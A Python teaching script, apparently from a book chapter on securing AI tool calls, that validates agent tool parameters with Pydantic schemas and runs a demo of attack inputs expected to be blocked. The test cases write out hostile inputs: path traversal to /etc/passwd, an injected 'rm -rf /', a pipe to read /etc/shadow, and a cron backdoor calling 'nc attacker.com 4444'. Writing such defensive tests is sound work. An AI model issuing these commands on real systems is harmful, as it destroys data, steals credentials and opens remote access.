"""
Pydantic Parameter Validation for AI Tool Calls

This script demonstrates how to use Pydantic schemas to validate
AI-generated tool parameters, blocking malicious inputs.

Chapter 14: "Pydantic schemas provide excellent default security
without requiring explicit validation code for common checks."
"""

import re
from typing import Optional, List, Literal
from pydantic import BaseModel, Field, field_validator, model_validator


# ============================================================
# PYDANTIC SCHEMAS FOR TOOL PARAMETERS
# ============================================================

# Allowed directories for file operations
ALLOWED_DIRECTORIES = [
    "/var/log/nexaguard/",
    "/home/user/data/",
    "/tmp/nexaguard-sandbox/",
]

# Allowed file extensions
ALLOWED_EXTENSIONS = [".log", ".txt", ".json", ".csv"]

# Dangerous shell characters
SHELL_METACHARACTERS = re.compile(r'[;&|`$(){}[\]<>\\\'"\n\r]')


class FileSearchParams(BaseModel):
    """Validated parameters for file search tool."""
    
    path: str = Field(
        max_length=256,
        description="Path to search in (must be in allowed directories)"
    )
    pattern: str = Field(
        max_length=100,
        description="Search pattern (no shell metacharacters)"
    )
    recursive: bool = Field(
        default=False,
        description="Whether to search subdirectories"
    )
    max_results: int = Field(
        default=100,
        ge=1,
        le=1000,
        description="Maximum results to return"
    )
    
    @field_validator('path')
    @classmethod
    def validate_path(cls, v: str) -> str:
        # Check for path traversal
        if '..' in v:
            raise ValueError('Path traversal sequences (..) not allowed')
        
        # Check for null bytes
        if '\x00' in v:
            raise ValueError('Null bytes not allowed in path')
        
        # Must start with allowed directory
        normalized = v.replace('\\', '/')
        if not any(normalized.startswith(allowed) for allowed in ALLOWED_DIRECTORIES):
            raise ValueError(
                f'Path must be within allowed directories: {ALLOWED_DIRECTORIES}'
            )
        
        return normalized
    
    @field_validator('pattern')
    @classmethod
    def validate_pattern(cls, v: str) -> str:
        # Check for shell metacharacters that could enable injection
        if SHELL_METACHARACTERS.search(v):
            raise ValueError(
                'Pattern contains dangerous characters. '
                'Only alphanumeric, *, ?, -, _, . allowed'
            )
        
        # Block overly broad wildcards
        if v in ['*', '**', '**/*', '*.*']:
            raise ValueError('Overly broad wildcards not allowed')
        
        return v


class LogQueryParams(BaseModel):
    """Validated parameters for log query tool."""
    
    log_name: Literal["app", "auth", "error", "access"] = Field(
        description="Log file to query (from allowed list)"
    )
    start_time: Optional[str] = Field(
        default=None,
        pattern=r'^\d{4}-\d{2}-\d{2}(T\d{2}:\d{2}:\d{2})?$',
        description="Start time in ISO format"
    )
    end_time: Optional[str] = Field(
        default=None,
        pattern=r'^\d{4}-\d{2}-\d{2}(T\d{2}:\d{2}:\d{2})?$',
        description="End time in ISO format"
    )
    filter_text: Optional[str] = Field(
        default=None,
        max_length=100,
        description="Text to filter for"
    )
    severity: Optional[Literal["DEBUG", "INFO", "WARN", "ERROR", "FATAL"]] = Field(
        default=None,
        description="Minimum severity level"
    )
    max_lines: int = Field(
        default=100,
        ge=1,
        le=10000,
        description="Maximum lines to return"
    )
    
    @field_validator('filter_text')
    @classmethod
    def validate_filter(cls, v: Optional[str]) -> Optional[str]:
        if v is None:
            return v
        
        # Block shell metacharacters
        if SHELL_METACHARACTERS.search(v):
            raise ValueError('Filter contains dangerous characters')
        
        return v


class SystemInfoParams(BaseModel):
    """Validated parameters for system info tool - very restricted."""
    
    info_type: Literal["cpu", "memory", "disk", "network", "uptime"] = Field(
        description="Type of system information to retrieve"
    )
    format: Literal["json", "text"] = Field(
        default="json",
        description="Output format"
    )
    
    # No arbitrary command execution - only predefined safe operations


class FileWriteParams(BaseModel):
    """Validated parameters for file write - requires extra care."""
    
    path: str = Field(max_length=256)
    content: str = Field(max_length=1_000_000)  # 1MB limit
    mode: Literal["create", "append"] = Field(default="create")
    
    @field_validator('path')
    @classmethod
    def validate_write_path(cls, v: str) -> str:
        # Even stricter for writes - only sandbox directory
        normalized = v.replace('\\', '/')
        
        if '..' in v:
            raise ValueError('Path traversal not allowed')
        
        if not normalized.startswith('/tmp/nexaguard-sandbox/'):
            raise ValueError('Can only write to sandbox directory')
        
        # Check extension
        if not any(normalized.endswith(ext) for ext in ALLOWED_EXTENSIONS):
            raise ValueError(f'File extension must be one of: {ALLOWED_EXTENSIONS}')
        
        return normalized


class DeleteFileParams(BaseModel):
    """Validated parameters for file deletion - highest risk."""
    
    path: str = Field(max_length=256)
    confirm_filename: str = Field(
        description="Must match the filename being deleted (safety check)"
    )
    
    @field_validator('path')
    @classmethod
    def validate_delete_path(cls, v: str) -> str:
        normalized = v.replace('\\', '/')
        
        if '..' in v:
            raise ValueError('Path traversal not allowed')
        
        if not normalized.startswith('/tmp/nexaguard-sandbox/'):
            raise ValueError('Can only delete from sandbox directory')
        
        return normalized
    
    @model_validator(mode='after')
    def check_confirmation(self) -> 'DeleteFileParams':
        """Ensure confirmation matches actual filename."""
        import os
        filename = os.path.basename(self.path)
        if self.confirm_filename != filename:
            raise ValueError(
                f'Confirmation "{self.confirm_filename}" does not match '
                f'filename "{filename}"'
            )
        return self


# ============================================================
# VALIDATION FUNCTION
# ============================================================

TOOL_SCHEMAS = {
    "file_search": FileSearchParams,
    "log_query": LogQueryParams,
    "system_info": SystemInfoParams,
    "file_write": FileWriteParams,
    "delete_file": DeleteFileParams,
}


def validate_tool_params(tool_name: str, params: dict) -> tuple[bool, str, Optional[BaseModel]]:
    """
    Validate AI-generated parameters against schema.
    Returns (valid, message, validated_params).
    """
    if tool_name not in TOOL_SCHEMAS:
        return False, f"Unknown tool: {tool_name}", None
    
    schema = TOOL_SCHEMAS[tool_name]
    
    try:
        validated = schema.model_validate(params)
        return True, "Parameters validated successfully", validated
    except Exception as e:
        # Extract meaningful error message
        error_msg = str(e)
        if "validation error" in error_msg.lower():
            # Pydantic validation errors are detailed
            return False, error_msg, None
        return False, f"Validation failed: {error_msg}", None


# ============================================================
# DEMONSTRATION
# ============================================================

def main():
    print("=" * 70)
    print("  PYDANTIC SCHEMA VALIDATION FOR TOOL PARAMETERS")
    print("  Blocking malicious AI-generated inputs")
    print("=" * 70)
    
    test_cases = [
        # Valid cases
        {
            "name": "Valid file search",
            "tool": "file_search",
            "params": {
                "path": "/var/log/nexaguard/app.log",
                "pattern": "ERROR",
                "recursive": False,
                "max_results": 50
            },
            "expected": "valid"
        },
        {
            "name": "Valid log query",
            "tool": "log_query",
            "params": {
                "log_name": "error",
                "filter_text": "connection timeout",
                "severity": "ERROR",
                "max_lines": 100
            },
            "expected": "valid"
        },
        
        # Attack cases
        {
            "name": "Path traversal attack",
            "tool": "file_search",
            "params": {
                "path": "../../../../etc/passwd",
                "pattern": "*"
            },
            "expected": "blocked"
        },
        {
            "name": "Command injection in pattern",
            "tool": "file_search",
            "params": {
                "path": "/var/log/nexaguard/app.log",
                "pattern": "error'; rm -rf /; echo '"
            },
            "expected": "blocked"
        },
        {
            "name": "Shell metacharacters in filter",
            "tool": "log_query",
            "params": {
                "log_name": "app",
                "filter_text": "admin | cat /etc/shadow"
            },
            "expected": "blocked"
        },
        {
            "name": "Invalid log name (arbitrary file)",
            "tool": "log_query",
            "params": {
                "log_name": "/etc/shadow",
                "filter_text": "root"
            },
            "expected": "blocked"
        },
        {
            "name": "Overly broad wildcard",
            "tool": "file_search",
            "params": {
                "path": "/var/log/nexaguard/",
                "pattern": "**/*"
            },
            "expected": "blocked"
        },
        {
            "name": "Write to system directory",
            "tool": "file_write",
            "params": {
                "path": "/etc/cron.d/backdoor",
                "content": "* * * * * root /bin/bash -c 'nc attacker.com 4444'"
            },
            "expected": "blocked"
        },
        {
            "name": "Delete without confirmation",
            "tool": "delete_file",
            "params": {
                "path": "/tmp/nexaguard-sandbox/important.txt",
                "confirm_filename": "wrong-name.txt"
            },
            "expected": "blocked"
        },
        {
            "name": "Null byte injection",
            "tool": "file_search",
            "params": {
                "path": "/var/log/nexaguard/app.log\x00.txt",
                "pattern": "error"
            },
            "expected": "blocked"
        },
        {
            "name": "Unknown tool attempt",
            "tool": "execute_shell",
            "params": {
                "command": "rm -rf /"
            },
            "expected": "blocked"
        },
    ]
    
    print("\n--- Running Validation Tests ---\n")
    
    valid_count = 0
    blocked_count = 0
    
    for test in test_cases:
        print("-" * 70)
        print(f"Test: {test['name']}")
        print(f"Expected: {test['expected'].upper()}")
        print("-" * 70)
        
        print(f"\n📞 Tool: {test['tool']}")
        print(f"📋 Params: {test['params']}")
        
        valid, message, validated = validate_tool_params(test['tool'], test['params'])
        
        if valid:
            print(f"\n✅ VALID - Parameters accepted")
            print(f"   Validated: {validated}")
            valid_count += 1
            
            if test['expected'] == 'blocked':
                print("   ⚠️  WARNING: Expected this to be blocked!")
        else:
            print(f"\n🚫 BLOCKED - {message[:100]}...")
            blocked_count += 1
            
            if test['expected'] == 'valid':
                print("   ⚠️  WARNING: Expected this to be valid!")
        
        print()
    
    print("=" * 70)
    print(f"  RESULTS: {valid_count} valid, {blocked_count} blocked")
    print("=" * 70)
    
    print("""
    KEY SCHEMA DEFENSES:
    
    1. PATH VALIDATION
       - Block '..' traversal sequences
       - Require paths start with allowed prefixes
       - Reject null bytes
    
    2. PATTERN/FILTER SANITIZATION
       - Block shell metacharacters: ; & | ` $ ( ) { } < >
       - Prevent overly broad wildcards
    
    3. LITERAL TYPES
       - log_name must be exactly "app", "auth", "error", or "access"
       - Cannot specify arbitrary file paths
    
    4. LENGTH LIMITS
       - Prevent DoS via huge inputs
       - max_results bounded to reasonable values
    
    5. CONFIRMATION MATCHING
       - Destructive operations require matching confirmation
       - Catches AI "mistakes" before damage
    """)
    
    print("=" * 70)
    print("Next: Run sandbox_protection.py for path canonicalization")
    print("=" * 70)


if __name__ == "__main__":
    main()
